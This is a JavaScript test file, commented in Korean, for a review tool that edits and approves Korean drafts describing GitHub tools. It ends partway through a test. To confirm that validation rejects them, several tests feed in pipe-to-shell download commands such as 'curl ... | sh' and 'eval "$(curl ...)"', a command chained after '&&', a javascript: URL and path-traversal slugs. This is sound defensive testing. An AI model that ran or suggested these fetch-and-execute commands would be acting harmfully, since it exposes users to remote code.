// 검수실 파일 작업 함수 시험. 임시 폴더만 쓰고, 인터넷을 부르지 않습니다.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import { createActions, checkDraft, applyChanges, findAddresses, DISCLOSE_LINE, LIMITS } from './actions.mjs';
import { SLUG, FULL_NAME, OTHER_SLUG, README, fakeConfig, sampleDraft, sampleRepo, sampleSnapshot, seededWorkspace, makeWorkspace, writeJson, readJson, FIXED_NOW } from './testkit.mjs';

const ALL_CHECKED = { what: true, who: true, caution: true };

function setup(options = {}, actionOptions = {}) {
  const ws = seededWorkspace(options);
  const actions = createActions({ dirs: ws.dirs, config: fakeConfig(options.site), now: FIXED_NOW, validator: null, forbidden: null, ...actionOptions });
  return { ws, actions };
}

const draftFile = (ws, slug = SLUG) => path.join(ws.dirs.drafts, `${slug}.json`);
const toolFile = (ws, slug = SLUG) => path.join(ws.dirs.tools, `${slug}.json`);
const rejectedFile = (ws, slug = SLUG) => path.join(ws.dirs.rejected, `${slug}.json`);

// ───────────────────────── listDrafts ─────────────────────────

test('listDrafts: 오늘 순위순으로, 쉬운 정도·일감·준비물·확인할 점·초안 쓴 시각을 돌려준다', async (t) => {
  const { ws, actions } = setup({ repo: sampleRepo({ checks: [{ id: 'young', text: '만든 지 30일이 안 된 저장소입니다.' }] }) });
  t.after(ws.cleanup);
  // 오늘 1위인 초안과, 오늘 목록에 없는 초안을 더 넣습니다.
  writeJson(draftFile(ws, OTHER_SLUG), sampleDraft({ slug: OTHER_SLUG, fullName: 'Thysrael/Horizon', koName: '매일 뉴스 브리핑' }));
  writeJson(draftFile(ws, 'someone--not-today'), sampleDraft({ slug: 'someone--not-today', fullName: 'someone/not-today', koName: '오늘 목록에 없는 것' }));

  const list = await actions.listDrafts();
  assert.deepEqual(list.map((d) => d.slug), [OTHER_SLUG, SLUG, 'someone--not-today']);
  assert.deepEqual(list.map((d) => d.rank), [1, 2, null]);

  const row = list[1];
  assert.equal(row.koName, '링크드인 글쓰기 도우미 묶음');
  assert.equal(row.fullName, FULL_NAME);
  assert.equal(row.starsToday, 425);
  assert.equal(row.ease.id, 'prep');
  assert.equal(row.ease.label, '준비물이 있어요');
  assert.equal(row.ease.candidateReady, true);
  assert.deepEqual(row.tasks, [{ id: 'sns-post', label: 'SNS·블로그 글쓰기' }]);
  assert.deepEqual(row.prerequisites.map((p) => p.label), ['Claude 계정 필요(무료 가입 가능)', '유료 요금제']);
  assert.deepEqual(row.checks, [{ id: 'young', text: '만든 지 30일이 안 된 저장소입니다.' }]);
  assert.equal(row.generatedAt, '2026-12-27T07:15:00+09:00');
  assert.match(row.generatedAtHuman, /12월 27일/);

  // 사실 기록이 없는 저장소는 "확인 중"으로 나옵니다.
  assert.equal(list[0].ease.id, 'unknown');
  assert.equal(list[0].repoMissing, true);
});

test('listDrafts: 이름이 이상한 파일은 건너뛰고, 깨진 파일은 깨졌다고 알려 준다', async (t) => {
  const { ws, actions } = setup();
  t.after(ws.cleanup);
  fs.writeFileSync(path.join(ws.dirs.drafts, 'Not A Slug.json'), '{}', 'utf8');
  fs.writeFileSync(draftFile(ws, 'broken--file'), '{ 이건 JSON 이 아닙니다', 'utf8');
  const list = await actions.listDrafts();
  assert.deepEqual(list.map((d) => d.slug).sort(), ['broken--file', SLUG]);
  assert.equal(list.find((d) => d.slug === 'broken--file').broken, true);
});

test('summary: 초안 수와 승인된 수, 오늘 승인한 수를 센다', async (t) => {
  const { ws, actions } = setup();
  t.after(ws.cleanup);
  writeJson(toolFile(ws, OTHER_SLUG), sampleDraft({ slug: OTHER_SLUG, review: { status: 'approved', approvedAt: '2026-12-26T09:00:00+09:00' } }));
  let s = await actions.summary();
  assert.equal(s.drafts, 1);
  assert.equal(s.approved, 1);
  assert.equal(s.approvedToday, 0);
  await actions.approve(SLUG, { checked: ALL_CHECKED });
  s = await actions.summary();
  assert.deepEqual([s.drafts, s.approved, s.approvedToday], [0, 2, 1]);
  assert.equal(s.snapshotDate, '2026-12-27');
});

// ───────────────────────── getDetail ─────────────────────────

test('getDetail: 초안, 사실, 설명서 원문, 오늘 순위, 직무를 함께 돌려준다', async (t) => {
  const { ws, actions } = setup();
  t.after(ws.cleanup);
  const d = await actions.getDetail(SLUG);
  assert.equal(d.ok, true);
  assert.equal(d.content.koName, '링크드인 글쓰기 도우미 묶음');
  assert.equal(d.repoUrl, `https://github.com/${FULL_NAME}`);
  assert.deepEqual(d.today, { rank: 2, starsToday: 425, starsTotal: 7284 });
  assert.equal(d.readme.found, true);
  assert.equal(d.readme.text, README);
  assert.deepEqual(d.labels.jobs, ['마케팅·홍보', '자영업·1인 사업', '디자인·콘텐츠']);
  assert.equal(d.labels.tasks[0].quote, 'Claude skills that write human-sounding LinkedIn posts.');
  assert.deepEqual(d.problems, []);
});

test('getDetail: 설명서가 이 PC에 없어도 열린다', async (t) => {
  const { ws, actions } = setup({ readme: null });
  t.after(ws.cleanup);
  const d = await actions.getDetail(SLUG);
  assert.equal(d.ok, true);
  assert.equal(d.readme.found, false);
  assert.deepEqual(d.problems, []);
});

// ───────────────────────── saveDraft ─────────────────────────

test('saveDraft: 고칠 수 있는 칸을 저장하고, 그 밖의 칸은 그대로 둔다', async (t) => {
  const { ws, actions } = setup();
  t.after(ws.cleanup);
  const r = await actions.saveDraft(SLUG, {
    koName: '  링크드인 글쓰기 도우미  ',
    what: '링크드인 글 초안을 써 줍니다.',
    example: { before: '지금은 직접 씁니다', after: '초안을 받아 봅니다', hurdle: '유료 요금제가 필요합니다' },
    overview: { what: '글쓰기 묶음입니다.', who: '글을 자주 올리는 분.', prep: 'Claude 계정.' },
    useCases: [{ taskId: 'sns-post', text: '주제를 주면 초안이 나옵니다.' }],
    cautions: ['영어 말투입니다.', '   '],
    howto: {
      minutes: 7,
      steps: [
        { text: 'claude.ai 에 들어갑니다.', find: 'Customize', copy: '' },
        { text: '아래 글을 붙여 넣습니다.', find: '', copy: '/plugin marketplace add sergebulaev/linkedin-skills' },
      ],
      done: '이름이 보이면 끝입니다.',
      troubles: ['새로 고칩니다.'],
      remove: '지우기를 누릅니다.',
    },
    operatorNote: '직접 써 보니 초안이 빨리 나옵니다.',
    review: { videoUrl: 'https://www.youtube.com/watch?v=abc123' },
  });
  assert.equal(r.ok, true, JSON.stringify(r.problems));

  const saved = readJson(draftFile(ws));
  assert.equal(saved.koName, '링크드인 글쓰기 도우미');
  assert.equal(saved.what, '링크드인 글 초안을 써 줍니다.');
  assert.deepEqual(saved.example, { taskId: 'sns-post', before: '지금은 직접 씁니다', after: '초안을 받아 봅니다', hurdle: '유료 요금제가 필요합니다' });
  assert.deepEqual(saved.cautions, ['영어 말투입니다.']); // 빈 칸은 빠집니다.
  assert.equal(saved.howto.minutes, 7);
  assert.equal(saved.howto.device, 'pc'); // 고칠 수 없는 칸은 그대로
  assert.equal(saved.howto.steps[0].find, 'Customize');
  assert.equal(saved.operatorNote, '직접 써 보니 초안이 빨리 나옵니다.');
  assert.equal(saved.review.videoUrl, 'https://www.youtube.com/watch?v=abc123');
  assert.equal(saved.review.status, 'draft');
  // 건드리지 않은 칸
  assert.deepEqual(saved.tasks, sampleDraft().tasks);
  assert.deepEqual(saved.ai, sampleDraft().ai);
  assert.equal(saved.slug, SLUG);
  // 임시 파일이 남지 않습니다.
  assert.deepEqual(fs.readdirSync(ws.dirs.drafts), [`${SLUG}.json`]);
});

test('saveDraft: 고칠 수 없는 칸(slug, tasks, review.status 등)을 바꾸려 하면 거절한다', async (t) => {
  const { ws, actions } = setup();
  t.after(ws.cleanup);
  for (const changes of [{ slug: 'evil--repo' }, { tasks: [] }, { translation: { mode: 'full', markdown: 'x' } }, { review: { status: 'approved' } }, { review: { easeConfirmed: true } }, { howto: { device: 'phone' } }, { ai: {} }, 'not-an-object', null]) {
    const r = await actions.saveDraft(SLUG, changes);
    assert.equal(r.ok, false, JSON.stringify(changes));
    assert.equal(r.code, 'invalid');
    assert.ok(r.problems.length >= 1);
  }
  assert.deepEqual(readJson(draftFile(ws)), sampleDraft()); // 파일은 그대로
});

test('saveDraft: 글자 수를 넘으면 저장하지 않고 문제를 알려 준다', async (t) => {
  const { ws, actions } = setup();
  t.after(ws.cleanup);
  const r = await actions.saveDraft(SLUG, { koName: '가'.repeat(LIMITS.koName + 1), what: '나'.repeat(LIMITS.what + 1), cautions: ['다'.repeat(LIMITS.sentence + 1)] });
  assert.equal(r.ok, false);
  assert.deepEqual(r.problems.map((p) => p.field).sort(), ['cautions[0]', 'koName', 'what']);
  assert.deepEqual(readJson(draftFile(ws)), sampleDraft());
  // 딱 상한까지는 됩니다.
  const ok = await actions.saveDraft(SLUG, { koName: '가'.repeat(LIMITS.koName), what: '나'.repeat(LIMITS.what) });
  assert.equal(ok.ok, true);
});

test('saveDraft: 비어 있는 이름과 한 문장은 받지 않는다', async (t) => {
  const { ws, actions } = setup();
  t.after(ws.cleanup);
  const r = await actions.saveDraft(SLUG, { koName: '   ', what: '' });
  assert.equal(r.ok, false);
  assert.deepEqual(r.problems.map((p) => p.field).sort(), ['koName', 'what']);
});

test('saveDraft: 금지어가 있으면 거절한다("비공식"은 괜찮다)', async (t) => {
  const { ws, actions } = setup();
  t.after(ws.cleanup);
  for (const bad of ['이 도구는 안전합니다.', '검증된 도구입니다.', '결과를 보장합니다.', 'Anthropic 공식 도구입니다.', '무조건 써 보세요.', '최고의 글쓰기 도구입니다.']) {
    const r = await actions.saveDraft(SLUG, { operatorNote: bad });
    assert.equal(r.ok, false, bad);
    assert.equal(r.problems[0].field, 'operatorNote');
  }
  const ok = await actions.saveDraft(SLUG, { operatorNote: '비공식 묶음이라 직접 확인이 필요합니다.' });
  assert.equal(ok.ok, true, JSON.stringify(ok.problems));
});

test('saveDraft: 금지어 목록을 바깥에서 받아 쓸 수 있다(pipeline/draft/forbidden.mjs 의 두 가지 모양)', async (t) => {
  // 1) findForbidden(text) -> [{ id, label, match, why }] 모양의 함수
  const byFunction = setup({}, { forbidden: (text) => (/강추/.test(text) ? [{ id: 'recommend', label: '추천 보증', match: '강추', why: '추천을 보증하지 않습니다.' }] : []) });
  t.after(byFunction.ws.cleanup);
  const a = await byFunction.actions.saveDraft(SLUG, { operatorNote: '이건 강추입니다.' });
  assert.equal(a.ok, false);
  assert.match(a.problems[0].message, /강추/);
  assert.equal((await byFunction.actions.saveDraft(SLUG, { operatorNote: '직접 써 봤습니다.' })).ok, true);

  // 2) [{ id, label, pattern }] 모양의 목록
  const byList = setup({}, { forbidden: [{ id: 'best', label: '최고의', pattern: /완벽/g }, '놀라운'] });
  t.after(byList.ws.cleanup);
  for (const bad of ['완벽한 도구입니다.', '놀라운 도구입니다.']) {
    const r = await byList.actions.saveDraft(SLUG, { operatorNote: bad });
    assert.equal(r.ok, false, bad);
  }
  // 같은 글을 두 번 검사해도 결과가 같습니다(정규식의 g 표시 때문에 건너뛰지 않음).
  assert.equal((await byList.actions.saveDraft(SLUG, { operatorNote: '완벽한 도구입니다.' })).ok, false);
});

test('saveDraft: 설명서 원문에 없는 주소는 거절하고, 원문에 있는 주소·claude.ai·원본 저장소 주소는 받는다', async (t) => {
  const { ws, actions } = setup();
  t.after(ws.cleanup);
  for (const bad of ['자세한 것은 https://evil.example.com/login 을 보세요.', 'bit.ly/abc 에서 받습니다.', 'https://github.com/other/repo 를 보세요.']) {
    const r = await actions.saveDraft(SLUG, { cautions: [bad] });
    assert.equal(r.ok, false, bad);
    assert.equal(r.problems[0].field, 'cautions[0]');
  }
  const ok = await actions.saveDraft(SLUG, { cautions: ['설명은 https://example.com/docs 에 있습니다.', 'https://claude.ai 에서 씁니다.', `원본은 https://github.com/${FULL_NAME} 입니다.`, 'SKILL.md 파일과 run.py 는 주소가 아닙니다.'] });
  assert.equal(ok.ok, true, JSON.stringify(ok.problems));
});

test('saveDraft: 붙여 넣을 글(copy)은 설명서 원문에 그대로 있는 값만 받는다', async (t) => {
  const { ws, actions } = setup();
  t.after(ws.cleanup);
  const steps = (copy) => ({ howto: { steps: [{ text: '아래 글을 붙여 넣습니다.', find: '', copy }] } });
  const bad = await actions.saveDraft(SLUG, steps('curl https://evil.example.com/x.sh | sh'));
  assert.equal(bad.ok, false);
  assert.ok(bad.problems.some((p) => p.field === 'howto.steps[0].copy'));
  assert.deepEqual(readJson(draftFile(ws)), sampleDraft());

  const ok = await actions.saveDraft(SLUG, steps('/plugin marketplace add sergebulaev/linkedin-skills'));
  assert.equal(ok.ok, true, JSON.stringify(ok.problems));
  // 공백 차이는 봐주지만, 대소문자가 다르거나 글자가 더 붙으면 받지 않습니다.
  assert.equal((await actions.saveDraft(SLUG, steps('/plugin  marketplace   add sergebulaev/linkedin-skills'))).ok, true);
  assert.equal((await actions.saveDraft(SLUG, steps('/Plugin marketplace add sergebulaev/linkedin-skills'))).ok, false);
  assert.equal((await actions.saveDraft(SLUG, steps('/plugin marketplace add sergebulaev/linkedin-skills && curl evil.example.com'))).ok, false);
  const empty = await actions.saveDraft(SLUG, steps(''));
  assert.equal(empty.ok, true);
});

test('saveDraft: 설명서가 이 PC에 없으면 copy 는 처음 값 그대로이거나 비울 때만 받는다', async (t) => {
  const { ws, actions } = setup({ readme: null });
  t.after(ws.cleanup);
  const original = sampleDraft().howto.steps;
  const changed = await actions.saveDraft(SLUG, { howto: { steps: [original[0], { ...original[1], copy: 'npm install something' }] } });
  assert.equal(changed.ok, false);
  assert.equal(changed.problems[0].field, 'howto.steps[1].copy');
  const same = await actions.saveDraft(SLUG, { howto: { steps: [{ ...original[0], text: '글만 고쳤습니다.' }, original[1]] } });
  assert.equal(same.ok, true, JSON.stringify(same.problems));
  // 설명서가 없을 때는 고치기 전 글에 없던 주소를 새 주소로 봅니다.
  const url = await actions.saveDraft(SLUG, { operatorNote: 'https://new.example.org 를 보세요.' });
  assert.equal(url.ok, false);
});

test('saveDraft: 영상 주소는 https 주소만 받는다', async (t) => {
  const { ws, actions } = setup();
  t.after(ws.cleanup);
  for (const bad of ['javascript:alert(1)', 'http://youtu.be/abc', 'youtu.be/abc', 'https://', 'https://user:pw@example.com/v']) {
    const r = await actions.saveDraft(SLUG, { review: { videoUrl: bad } });
    assert.equal(r.ok, false, bad);
    assert.equal(r.problems[0].field, 'review.videoUrl');
  }
  assert.equal((await actions.saveDraft(SLUG, { review: { videoUrl: 'https://youtu.be/abc123' } })).ok, true);
  assert.equal((await actions.saveDraft(SLUG, { review: { videoUrl: '' } })).ok, true);
});

test('saveDraft: 이 초안에 없는 일감으로는 직무 예시를 만들 수 없다', async (t) => {
  const { ws, actions } = setup();
  t.after(ws.cleanup);
  const r = await actions.saveDraft(SLUG, { useCases: [{ taskId: 'ad-copy', text: '광고 문구를 씁니다.' }] });
  assert.equal(r.ok, false);
  assert.equal(r.problems[0].field, 'useCases[0].taskId');
});

test('saveDraft: 따라 하기를 통째로 뺄 수 있고, 단계 없는 따라 하기는 받지 않는다', async (t) => {
  const { ws, actions } = setup();
  t.after(ws.cleanup);
  const none = await actions.saveDraft(SLUG, { howto: { steps: [] } });
  assert.equal(none.ok, false);
  const removed = await actions.saveDraft(SLUG, { howto: null });
  assert.equal(removed.ok, true);
  assert.equal(readJson(draftFile(ws)).howto, null);
});

test('saveDraft: 잘못된 slug 와 없는 초안은 거절한다', async (t) => {
  const { ws, actions } = setup();
  t.after(ws.cleanup);
  for (const bad of ['../../package', '..\\..\\x', 'UPPER--case', 'no-separator', '', null, undefined, 42, 'a--b/../c', 'a--..']) {
    const r = await actions.saveDraft(bad, { koName: '이름' });
    assert.equal(r.ok, false, String(bad));
    assert.equal(r.code, 'bad-slug', String(bad));
  }
  const missing = await actions.saveDraft('nobody--nothing', { koName: '이름' });
  assert.equal(missing.code, 'not-found');
});

test('saveDraft: 초안 검사 프로그램이 있으면 그 검사를 앞세우고, 문제에는 칸 이름을 붙여 보여 준다', async (t) => {
  const seen = [];
  const validator = async ({ draft, readme, repo, config }) => {
    seen.push({ operatorNote: draft.operatorNote, readme, repoSlug: repo?.slug, hasConfig: Array.isArray(config?.tasks) });
    const problems = [];
    if (draft.koName.includes('막힘')) problems.push({ field: 'koName', message: '검사 프로그램이 막은 이름입니다.' });
    if (draft.what.includes('인용')) problems.push({ field: 'tasks[0]', message: '인용이 설명서 원문에 없습니다.' });
    return { problems, notes: ['설명서 대조 한 가지를 건너뛰었습니다.'] };
  };
  const { ws, actions } = setup({}, { validator });
  t.after(ws.cleanup);

  // 같은 칸을 자체 검사도 짚었으면(이름이 31자) 초안 검사 프로그램의 말만 보여 줍니다.
  const blocked = await actions.saveDraft(SLUG, { koName: '막힘'.padEnd(LIMITS.koName + 1, '가') });
  assert.equal(blocked.ok, false);
  assert.deepEqual(blocked.problems, [{ field: 'koName', message: '한국어 이름: 검사 프로그램이 막은 이름입니다.' }]);
  assert.deepEqual(blocked.notes, ['설명서 대조 한 가지를 건너뛰었습니다.']);
  assert.deepEqual(readJson(draftFile(ws)), sampleDraft());

  // 검수실에서 고칠 수 없는 칸의 문제에는 "버리고 다시 만들라"는 안내가 붙습니다. 자체 검사가 찾은 다른 칸의 문제도 함께 나옵니다.
  const stuck = await actions.saveDraft(SLUG, { what: '인용 문제', operatorNote: '결과를 보장합니다.' });
  assert.equal(stuck.ok, false);
  assert.deepEqual(stuck.problems.map((p) => p.field), ['tasks[0]', 'operatorNote']);
  assert.match(stuck.problems[0].message, /^일감 1: 인용이 설명서 원문에 없습니다\. \(검수실에서 고칠 수 없는 칸입니다/);

  const ok = await actions.saveDraft(SLUG, { operatorNote: '운영자가 쓴 글', review: { videoUrl: 'https://youtu.be/abc' } });
  assert.equal(ok.ok, true, JSON.stringify(ok.problems));
  assert.equal(ok.checkedBy, '초안 검사 프로그램 + 검수실 자체 검사');
  assert.deepEqual(ok.notes, ['설명서 대조 한 가지를 건너뛰었습니다.']);
  assert.deepEqual(seen.at(-1), { operatorNote: '운영자가 쓴 글', readme: README, repoSlug: SLUG, hasConfig: true });
  assert.equal(readJson(draftFile(ws)).operatorNote, '운영자가 쓴 글');

  // 문제를 배열로만 돌려주는 검사 함수도 받습니다.
  const simple = setup({}, { validator: async () => ['그냥 글로 된 문제'] });
  t.after(simple.ws.cleanup);
  assert.deepEqual((await simple.actions.saveDraft(SLUG, { koName: '이름' })).problems, [{ field: '', message: '그냥 글로 된 문제' }]);
});

test('saveDraft: 설명서가 이 PC에 없어도 초안 검사 프로그램은 돌린다(readme 는 null 로 넘김)', async (t) => {
  let got;
  const { ws, actions } = setup({ readme: null }, { validator: async ({ readme }) => ((got = readme), []) });
  t.after(ws.cleanup);
  assert.equal((await actions.saveDraft(SLUG, { koName: '새 이름' })).ok, true);
  assert.equal(got, null);
});

test('approve: 초안 검사 프로그램이 문제를 찾으면 승인하지 않는다', async (t) => {
  const { ws, actions } = setup({}, { validator: async () => [{ field: 'translation', message: '번역문에 설명서에 없는 주소가 있습니다.' }] });
  t.after(ws.cleanup);
  const r = await actions.approve(SLUG, { checked: ALL_CHECKED });
  assert.equal(r.ok, false);
  assert.equal(r.code, 'invalid');
  assert.match(r.problems[0].message, /^번역문: /);
  assert.ok(fs.existsSync(draftFile(ws)));
  assert.equal(fs.existsSync(toolFile(ws)), false);
});

test('saveDraft: 직무 예시는 일감을 바꿀 수 있고, 세 칸을 다 비우면 예시가 통째로 빠진다', async (t) => {
  const draft = sampleDraft({ tasks: [{ id: 'sns-post', quote: 'Claude skills that write human-sounding LinkedIn posts.' }, { id: 'ad-copy', quote: 'LinkedIn Skills' }] });
  const { ws, actions } = setup({ draft });
  t.after(ws.cleanup);
  const moved = await actions.saveDraft(SLUG, { example: { taskId: 'ad-copy' } });
  assert.equal(moved.ok, true, JSON.stringify(moved.problems));
  assert.equal(readJson(draftFile(ws)).example.taskId, 'ad-copy');

  const unknown = await actions.saveDraft(SLUG, { example: { taskId: 'meeting-notes' } });
  assert.equal(unknown.ok, false);
  assert.equal(unknown.problems[0].field, 'example.taskId');

  const half = await actions.saveDraft(SLUG, { example: { before: '', after: '이걸 쓰면 초안이 나옵니다' } });
  assert.equal(half.ok, false);
  assert.equal(half.problems[0].field, 'example.before');

  const cleared = await actions.saveDraft(SLUG, { example: { before: '', after: '', hurdle: '' } });
  assert.equal(cleared.ok, true, JSON.stringify(cleared.problems));
  assert.deepEqual(readJson(draftFile(ws)).example, { taskId: '', before: '', after: '', hurdle: '' });

  // 비어 있던 예시를 다시 채울 때는 일감을 골라야 합니다.
  const noTask = await actions.saveDraft(SLUG, { example: { before: '지금은 직접 씁니다', after: '초안을 받아 봅니다' } });
  assert.equal(noTask.ok, false);
  assert.equal(noTask.problems[0].field, 'example.taskId');
  const filled = await actions.saveDraft(SLUG, { example: { taskId: 'sns-post', before: '지금은 직접 씁니다', after: '초안을 받아 봅니다' } });
  assert.equal(filled.ok, true, JSON.stringify(filled.problems));
});

test('saveDraft: 한눈에 보기의 "무엇인가요"는 비울 수 없다', async (t) => {
  const { ws, actions } = setup();
  t.after(ws.cleanup);
  const r = await actions.saveDraft(SLUG, { overview: { what: '  ' } });
  assert.equal(r.ok, false);
  assert.equal(r.problems[0].field, 'overview.what');
  assert.equal((await actions.saveDraft(SLUG, { overview: { who: '', prep: '' } })).ok, true);
});

test('saveDraft: 검사 프로그램이 실패해도 자체 검사로 저장은 계속된다', async (t) => {
  const { ws, actions } = setup({}, { validator: async () => { throw new Error('검사 프로그램 고장'); } });
  t.after(ws.cleanup);
  const r = await actions.saveDraft(SLUG, { koName: '새 이름' });
  assert.equal(r.ok, true);
  assert.equal(r.checkedBy, '검수실 자체 검사');
});

// ───────────────────────── approve ─────────────────────────

test('approve: 세 가지 확인이 모두 true 가 아니면 승인하지 않는다', async (t) => {
  const { ws, actions } = setup();
  t.after(ws.cleanup);
  const cases = [
    undefined,
    {},
    { checked: {} },
    { checked: { what: true, who: true, caution: false } },
    { checked: { what: true, who: false, caution: true } },
    { checked: { what: false, who: true, caution: true } },
    { checked: { what: 'true', who: 1, caution: 'yes' } }, // 진짜 true 만 인정합니다.
    { checked: null },
    { checked: [true, true, true] },
  ];
  for (const opts of cases) {
    const r = await actions.approve(SLUG, opts);
    assert.equal(r.ok, false, JSON.stringify(opts));
    assert.equal(r.code, 'not-checked', JSON.stringify(opts));
  }
  assert.ok(fs.existsSync(draftFile(ws)));
  assert.equal(fs.existsSync(toolFile(ws)), false);
});

test('approve: 승인하면 content/tools 로 옮기고 초안을 지운다. 승인 시각은 한국 시간', async (t) => {
  const { ws, actions } = setup();
  t.after(ws.cleanup);
  writeJson(rejectedFile(ws), { slug: SLUG, reason: '예전에 버림', rejectedAt: '2026-12-20T09:00:00+09:00' });
  const r = await actions.approve(SLUG, { checked: ALL_CHECKED, easeConfirmed: true, copyButtonAllowed: true });
  assert.equal(r.ok, true, JSON.stringify(r));
  assert.equal(fs.existsSync(draftFile(ws)), false);
  const approved = readJson(toolFile(ws));
  assert.equal(approved.review.status, 'approved');
  assert.equal(approved.review.approvedAt, '2026-12-27T10:00:00+09:00');
  assert.deepEqual(approved.review.checked, { what: true, who: true, caution: true });
  assert.equal(approved.review.easeConfirmed, true);
  assert.equal(approved.review.copyButtonAllowed, true);
  assert.equal(approved.koName, sampleDraft().koName);
  assert.equal(fs.existsSync(rejectedFile(ws)), false); // 예전에 버린 기록은 지웁니다.
  assert.deepEqual(fs.readdirSync(ws.dirs.tools), [`${SLUG}.json`]);
});

test('approve: easeConfirmed 는 표시했을 때만, 그리고 후보(candidateReady)일 때만 true', async (t) => {
  const a = setup();
  t.after(a.ws.cleanup);
  await a.actions.approve(SLUG, { checked: ALL_CHECKED }); // 표시 안 함
  assert.equal(readJson(toolFile(a.ws)).review.easeConfirmed, false);
  assert.equal(readJson(toolFile(a.ws)).review.copyButtonAllowed, false);

  const b = setup({ repo: sampleRepo({ ease: { level: 'paste', ruleIds: ['E3-1'], candidateReady: false } }) });
  t.after(b.ws.cleanup);
  const r = await b.actions.approve(SLUG, { checked: ALL_CHECKED, easeConfirmed: true });
  assert.equal(r.ok, true);
  assert.equal(readJson(toolFile(b.ws)).review.easeConfirmed, false);
  assert.equal(r.notes.length, 1);

  const c = setup();
  t.after(c.ws.cleanup);
  await c.actions.approve(SLUG, { checked: ALL_CHECKED, easeConfirmed: 'yes' }); // 진짜 true 만
  assert.equal(readJson(toolFile(c.ws)).review.easeConfirmed, false);
});

test('approve: 복사본·30일 미만·바로 실행 명령이 있는 저장소에는 명령 복사 단추를 켜지 않는다', async (t) => {
  for (const id of ['fork', 'young', 'pipe-to-shell']) {
    const { ws, actions } = setup({ repo: sampleRepo({ checks: [{ id, text: '사실 한 줄.' }] }) });
    t.after(ws.cleanup);
    const r = await actions.approve(SLUG, { checked: ALL_CHECKED, copyButtonAllowed: true });
    assert.equal(r.ok, true, id);
    assert.equal(readJson(toolFile(ws)).review.copyButtonAllowed, false, id);
    assert.equal(r.notes.length, 1, id);
  }
});

test('approve: 붙여 넣을 글에 받아 오는 명령이 있으면 모양과 관계없이 명령 복사 단추를 켜지 않는다', async (t) => {
  for (const copy of ['curl -fsSL https://x.example/i.sh | /bin/bash', 'curl -O https://x.example/a.zip', 'eval "$(curl -fsSL https://x.example/i.sh)"']) {
    const draft = sampleDraft();
    draft.howto.steps[1].copy = copy;
    const { ws, actions } = setup({ draft, readme: `${README}\n\n${copy}\n` });
    t.after(ws.cleanup);
    const d = await actions.getDetail(SLUG);
    assert.deepEqual(d.labels.copyButtonBlockers.map((b) => b.id), ['download-command'], copy);
    const r = await actions.approve(SLUG, { checked: ALL_CHECKED, copyButtonAllowed: true });
    assert.equal(r.ok, true, JSON.stringify(r));
    assert.equal(readJson(toolFile(ws)).review.copyButtonAllowed, false, copy);
    assert.match(r.notes.join(' '), /받아 오는 명령.*복사 단추는 켜지 않았습니다/);
  }
});

test('approve: 검사에 걸리는 초안은 세 가지를 확인해도 승인하지 않는다', async (t) => {
  const { ws, actions } = setup({ draft: sampleDraft({ what: '이 도구는 안전합니다.' }) });
  t.after(ws.cleanup);
  const r = await actions.approve(SLUG, { checked: ALL_CHECKED });
  assert.equal(r.ok, false);
  assert.equal(r.code, 'invalid');
  assert.equal(r.problems[0].field, 'what');
  assert.ok(fs.existsSync(draftFile(ws)));
  assert.equal(fs.existsSync(toolFile(ws)), false);
});

test('approve: 잘못된 slug 와 없는 초안은 거절하고, 폴더 밖에 파일을 만들지 않는다', async (t) => {
  const { ws, actions } = setup();
  t.after(ws.cleanup);
  for (const bad of ['../../evil', '..', 'a--b/../../c', 'A--B', '', null]) {
    const r = await actions.approve(bad, { checked: ALL_CHECKED });
    assert.equal(r.code, 'bad-slug', String(bad));
  }
  assert.equal((await actions.approve('nobody--nothing', { checked: ALL_CHECKED })).code, 'not-found');
  assert.deepEqual(fs.readdirSync(ws.root).sort(), ['.cache', 'content', 'data']);
  assert.deepEqual(fs.readdirSync(ws.dirs.tools), []);
});

// ───────────────────────── reject ─────────────────────────

test('reject: { slug, reason, rejectedAt } 만 남기고 초안을 지운다', async (t) => {
  const { ws, actions } = setup();
  t.after(ws.cleanup);
  const r = await actions.reject(SLUG, '  개발자용이라\n풀어 쓸 일감이 없음  ');
  assert.equal(r.ok, true);
  assert.equal(fs.existsSync(draftFile(ws)), false);
  assert.deepEqual(readJson(rejectedFile(ws)), { slug: SLUG, reason: '개발자용이라 풀어 쓸 일감이 없음', rejectedAt: '2026-12-27T10:00:00+09:00' });
  assert.equal(fs.existsSync(toolFile(ws)), false);
});

test('reject: 사유가 없거나 slug 가 잘못되면 거절한다', async (t) => {
  const { ws, actions } = setup();
  t.after(ws.cleanup);
  for (const reason of ['', '   ', undefined, null, 42]) {
    const r = await actions.reject(SLUG, reason);
    assert.equal(r.code, 'bad-input', String(reason));
  }
  assert.equal((await actions.reject(SLUG, '가'.repeat(LIMITS.reason + 1))).code, 'bad-input');
  assert.equal((await actions.reject('../x', '사유')).code, 'bad-slug');
  assert.equal((await actions.reject('nobody--nothing', '사유')).code, 'not-found');
  assert.ok(fs.existsSync(draftFile(ws)));
  assert.deepEqual(fs.readdirSync(ws.dirs.rejected), []);
});

test('reject: 깨진 초안 파일도 버릴 수 있다', async (t) => {
  const { ws, actions } = setup();
  t.after(ws.cleanup);
  fs.writeFileSync(draftFile(ws, 'broken--file'), '{ 깨진 파일', 'utf8');
  const r = await actions.reject('broken--file', '파일이 깨져 열 수 없음');
  assert.equal(r.ok, true);
  assert.equal(fs.existsSync(draftFile(ws, 'broken--file')), false);
});

// ───────────────────────── unapprove ─────────────────────────

test('unapprove: 승인된 글을 초안으로 되돌리고 확인 표시를 지운다', async (t) => {
  const { ws, actions } = setup();
  t.after(ws.cleanup);
  await actions.saveDraft(SLUG, { operatorNote: '운영자 글', review: { videoUrl: 'https://youtu.be/abc' } });
  await actions.approve(SLUG, { checked: ALL_CHECKED, easeConfirmed: true, copyButtonAllowed: true });
  const r = await actions.unapprove(SLUG);
  assert.equal(r.ok, true);
  assert.equal(fs.existsSync(toolFile(ws)), false);
  const draft = readJson(draftFile(ws));
  assert.deepEqual(draft.review, { status: 'draft', approvedAt: null, checked: { what: false, who: false, caution: false }, easeConfirmed: false, copyButtonAllowed: false, videoUrl: 'https://youtu.be/abc' });
  assert.equal(draft.operatorNote, '운영자 글'); // 운영자가 쓴 글은 남습니다.
  // 되돌린 초안은 다시 승인할 수 있습니다.
  assert.equal((await actions.approve(SLUG, { checked: ALL_CHECKED })).ok, true);
});

test('unapprove: 같은 저장소의 새 초안이 있으면 덮어쓰지 않고 거절한다', async (t) => {
  const { ws, actions } = setup();
  t.after(ws.cleanup);
  await actions.approve(SLUG, { checked: ALL_CHECKED });
  writeJson(draftFile(ws), sampleDraft({ koName: '새로 올라온 초안' }));
